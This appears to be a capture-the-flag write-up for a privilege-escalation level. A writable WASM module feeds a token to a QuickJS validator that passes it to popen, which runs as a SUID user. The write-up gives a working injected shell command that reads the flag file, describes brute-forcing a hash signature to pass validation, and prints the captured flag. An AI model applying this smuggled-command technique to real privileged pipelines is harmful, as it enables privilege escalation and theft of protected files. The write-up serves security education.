# level10 (boss) — command injection through a WASM -> JS pipeline

## Flag
g457ws0du8osi4t4tlea00cxe

## Context
- enzo_runner is SUID flag10; it triggers pipeline.sh:
    wasmtime enzo.wasm | qjs validate.js
  so wasmtime's stdout becomes the "token" read by validate.js (std.in.getline()).
- enzo.wasm is group-writable (group level10) -> we control that token.
- validate.js (QuickJS) validates the token, then dispatches to a handler that runs
  std.popen('<prefix> ' + field1, 'r') -> a SHELL command, executed as flag10.

## Token format demanded by validate.js
  v1 : <field1> : <signature>
- field0 == "v1"; exactly 3 fields (split on ':') so field1 contains no ':'.
- field1 (xs[1]) is concatenated into the shell command -> the injection point.
- signature (xs[2]) must equal FNV-1a(field1) as 8-hex lowercase (_verify), AND its
  first 2 chars must be fc / d0 / a4 so dispatch finds a handler
  (fc->logger, d0->systemctl, a4->ping; all three popen a shell).

## Exploit
1. field1 = shell injection (no ':'):
     ; cat /home/flag10/.flag > /tmp/flag10.txt ; chmod 666 /tmp/flag10.txt ; #N
   (" #N" is a shell comment used as tunable filler)
2. Brute-force N until FNV-1a(field1) starts with fc/d0/a4
   -> N=42, signature d0bf9a4f (d0 -> systemctl handler).
3. Token: v1:; cat /home/flag10/.flag > /tmp/flag10.txt ; chmod 666 /tmp/flag10.txt ; #42:d0bf9a4f
4. Build enzo.wasm to print that token line to stdout (WASI fd_write on fd 1),
   compiled with wat2wasm over /opt/snowcrash/level10/enzo.wasm.
5. Pipeline runs as flag10 -> token -> validate.js -> popen('systemctl reload '+field1)
   -> our cat runs as flag10 -> flag written to /tmp/flag10.txt.

## Security lesson
Two chained flaws: (a) an unprivileged user controls the pipeline input (writable
enzo.wasm); (b) validate.js builds a shell command from that input and runs it via
popen -> classic command injection. Never feed externally-controlled data into a
shell, and never let an unprivileged user supply the input a privileged pipeline runs.
